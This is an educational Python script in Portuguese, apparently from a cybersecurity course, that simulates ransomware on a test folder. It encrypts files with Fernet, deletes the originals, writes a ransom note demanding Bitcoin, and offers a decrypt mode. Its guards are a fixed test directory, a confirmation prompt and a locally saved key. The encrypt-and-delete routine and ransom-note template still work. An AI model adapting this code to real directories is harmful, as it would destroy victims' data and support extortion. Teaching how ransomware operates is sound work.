"""
ransomware_simulado.py
======================
SIMULAÇÃO EDUCACIONAL DE RANSOMWARE — AMBIENTE CONTROLADO

⚠️  AVISO: Este script é EXCLUSIVAMENTE para fins educacionais.
    Execute SOMENTE em ambiente controlado com arquivos de teste.
    NÃO use em sistemas reais ou de produção.

Autor: Projeto DIO — Cibersegurança
Descrição:
    Demonstra como ransomwares criptografam arquivos e exibem
    mensagem de resgate, usando criptografia Fernet (AES-128-CBC).
"""

import os
import sys
import argparse
from pathlib import Path
from datetime import datetime
from cryptography.fernet import Fernet

# ─────────────────────────────────────────────
# CONFIGURAÇÕES — altere apenas em ambiente de teste
# ─────────────────────────────────────────────
DIRETORIO_ALVO = Path("arquivos_teste")          # Pasta com arquivos de teste
ARQUIVO_CHAVE  = Path("chave_secreta.key")       # Onde a chave será salva
EXTENSAO_CIFRADA = ".bloqueado"                  # Extensão adicionada após cifrar
ARQUIVO_RESGATE  = DIRETORIO_ALVO / "LEIA_ME_RESGATE.txt"

MENSAGEM_RESGATE = """
╔══════════════════════════════════════════════════════════════╗
║              ⚠️   SEUS ARQUIVOS FORAM BLOQUEADOS   ⚠️        ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  Todos os seus arquivos foram criptografados com AES-256.   ║
║                                                              ║
║  Para recuperá-los, siga as instruções:                      ║
║                                                              ║
║  1. Não tente remover este programa                          ║
║  2. Não renomeie os arquivos cifrados                        ║
║  3. Entre em contato: resgate@[FALSO-DOMINIO].onion          ║
║  4. Envie 0.05 BTC para a carteira: [ENDEREÇO FICTÍCIO]      ║
║                                                              ║
║  Você tem 72 horas antes da chave ser destruída.             ║
║                                                              ║
║  ────────────────────────────────────────────────────────   ║
║  [SIMULAÇÃO EDUCACIONAL — NENHUM ARQUIVO FOI REALMENTE      ║
║   DANIFICADO. ESTA É UMA DEMONSTRAÇÃO CONTROLADA.]           ║
╚══════════════════════════════════════════════════════════════╝

Data/Hora do bloqueio: {timestamp}
Arquivos afetados: {total_arquivos}
"""

# ─────────────────────────────────────────────
# FUNÇÕES PRINCIPAIS
# ─────────────────────────────────────────────

def gerar_chave() -> bytes:
    """Gera uma chave Fernet aleatória e a salva em disco."""
    chave = Fernet.generate_key()
    with open(ARQUIVO_CHAVE, "wb") as f:
        f.write(chave)
    print(f"[✓] Chave gerada e salva em: {ARQUIVO_CHAVE}")
    print(f"    Chave (simulação): {chave.decode()[:20]}...")
    return chave


def carregar_chave() -> bytes:
    """Carrega a chave salva em disco."""
    if not ARQUIVO_CHAVE.exists():
        print(f"[✗] Chave não encontrada: {ARQUIVO_CHAVE}")
        print("    Execute primeiro com --modo cifrar")
        sys.exit(1)
    with open(ARQUIVO_CHAVE, "rb") as f:
        return f.read()


def listar_arquivos_alvo(diretorio: Path) -> list[Path]:
    """Lista arquivos no diretório alvo (exclui o próprio arquivo de resgate)."""
    arquivos = []
    for arquivo in diretorio.iterdir():
        if arquivo.is_file() and arquivo.name != ARQUIVO_RESGATE.name:
            if not arquivo.suffix == EXTENSAO_CIFRADA:
                arquivos.append(arquivo)
    return arquivos


def cifrar_arquivo(cipher: Fernet, caminho: Path) -> Path:
    """
    Cifra um único arquivo:
    1. Lê os bytes originais
    2. Cifra com Fernet
    3. Salva com nova extensão
    4. Remove o original
    """
    with open(caminho, "rb") as f:
        dados_originais = f.read()

    dados_cifrados = cipher.encrypt(dados_originais)

    novo_caminho = caminho.with_suffix(caminho.suffix + EXTENSAO_CIFRADA)
    with open(novo_caminho, "wb") as f:
        f.write(dados_cifrados)

    # Remove o arquivo original (simulando o comportamento real)
    caminho.unlink()

    return novo_caminho


def decifrar_arquivo(cipher: Fernet, caminho: Path) -> Path:
    """
    Decifra um único arquivo:
    1. Lê os bytes cifrados
    2. Decifra com Fernet
    3. Salva com nome original (sem extensão .bloqueado)
    4. Remove o arquivo cifrado
    """
    with open(caminho, "rb") as f:
        dados_cifrados = f.read()

    dados_originais = cipher.decrypt(dados_cifrados)

    # Remove a extensão ".bloqueado" para restaurar o nome original
    nome_original = caminho.stem  # ex: "documento.txt" de "documento.txt.bloqueado"
    caminho_original = caminho.parent / nome_original

    with open(caminho_original, "wb") as f:
        f.write(dados_originais)

    caminho.unlink()

    return caminho_original


def executar_cifragem():
    """Fluxo completo de cifragem (simula o ataque)."""
    print("\n" + "═" * 60)
    print("  🔐 SIMULAÇÃO DE RANSOMWARE — MODO CIFRAGEM")
    print("═" * 60)

    # Valida diretório
    if not DIRETORIO_ALVO.exists():
        print(f"[✗] Diretório '{DIRETORIO_ALVO}' não encontrado.")
        print("    Execute gerar_arquivos_teste.py primeiro.")
        sys.exit(1)

    arquivos = listar_arquivos_alvo(DIRETORIO_ALVO)
    if not arquivos:
        print("[!] Nenhum arquivo encontrado para cifrar.")
        sys.exit(0)

    print(f"\n[→] {len(arquivos)} arquivo(s) encontrado(s) para cifragem:")
    for a in arquivos:
        print(f"    • {a.name}")

    # Confirmação de segurança
    print("\n⚠️  ATENÇÃO: Esta operação irá cifrar os arquivos acima.")
    confirmacao = input("    Digite 'SIM' para continuar: ")
    if confirmacao.strip().upper() != "SIM":
        print("[✗] Operação cancelada pelo usuário.")
        sys.exit(0)

    # Gera chave e inicializa cipher
    chave = gerar_chave()
    cipher = Fernet(chave)

    # Cifra cada arquivo
    print(f"\n[→] Iniciando cifragem...")
    cifrados = []
    for arquivo in arquivos:
        try:
            novo = cifrar_arquivo(cipher, arquivo)
            cifrados.append(novo)
            print(f"    [✓] {arquivo.name} → {novo.name}")
        except Exception as e:
            print(f"    [✗] Erro em {arquivo.name}: {e}")

    # Gera nota de resgate
    timestamp = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    nota = MENSAGEM_RESGATE.format(
        timestamp=timestamp,
        total_arquivos=len(cifrados)
    )
    with open(ARQUIVO_RESGATE, "w", encoding="utf-8") as f:
        f.write(nota)

    print(f"\n[✓] Nota de resgate criada: {ARQUIVO_RESGATE}")
    print(f"\n{'═'*60}")
    print(f"  Cifragem concluída! {len(cifrados)}/{len(arquivos)} arquivo(s) afetado(s).")
    print(f"  A chave está salva em: {ARQUIVO_CHAVE}")
    print(f"  Para recuperar, use: python ransomware_simulado.py --modo decifrar")
    print("═" * 60 + "\n")


def executar_decifragem():
    """Fluxo completo de decifragem (simula o pagamento/recuperação)."""
    print("\n" + "═" * 60)
    print("  🔓 SIMULAÇÃO DE RANSOMWARE — MODO DECIFRAGEM")
    print("═" * 60)

    chave = carregar_chave()
    cipher = Fernet(chave)

    # Lista arquivos cifrados
    arquivos_cifrados = [
        f for f in DIRETORIO_ALVO.iterdir()
        if f.is_file() and f.suffix == EXTENSAO_CIFRADA
    ]

    if not arquivos_cifrados:
        print("[!] Nenhum arquivo cifrado encontrado.")
        sys.exit(0)

    print(f"\n[→] {len(arquivos_cifrados)} arquivo(s) para decifrar:")
    for a in arquivos_cifrados:
        print(f"    • {a.name}")

    # Decifra cada arquivo
    print(f"\n[→] Iniciando decifragem...")
    restaurados = []
    for arquivo in arquivos_cifrados:
        try:
            original = decifrar_arquivo(cipher, arquivo)
            restaurados.append(original)
            print(f"    [✓] {arquivo.name} → {original.name}")
        except Exception as e:
            print(f"    [✗] Erro em {arquivo.name}: {e}")

    # Remove nota de resgate
    if ARQUIVO_RESGATE.exists():
        ARQUIVO_RESGATE.unlink()
        print(f"\n[✓] Nota de resgate removida.")

    print(f"\n{'═'*60}")
    print(f"  Decifragem concluída! {len(restaurados)}/{len(arquivos_cifrados)} arquivo(s) restaurado(s).")
    print("═" * 60 + "\n")


# ─────────────────────────────────────────────
# PONTO DE ENTRADA
# ─────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="Simulação educacional de ransomware",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemplos:
  python ransomware_simulado.py --modo cifrar
  python ransomware_simulado.py --modo decifrar

⚠️  Execute somente em ambiente controlado com arquivos de teste!
        """
    )
    parser.add_argument(
        "--modo",
        choices=["cifrar", "decifrar"],
        required=True,
        help="'cifrar' para simular o ataque, 'decifrar' para restaurar"
    )

    args = parser.parse_args()

    print("\n⚠️  [SIMULAÇÃO EDUCACIONAL — APENAS PARA FINS DIDÁTICOS] ⚠️\n")

    if args.modo == "cifrar":
        executar_cifragem()
    else:
        executar_decifragem()


if __name__ == "__main__":
    main()
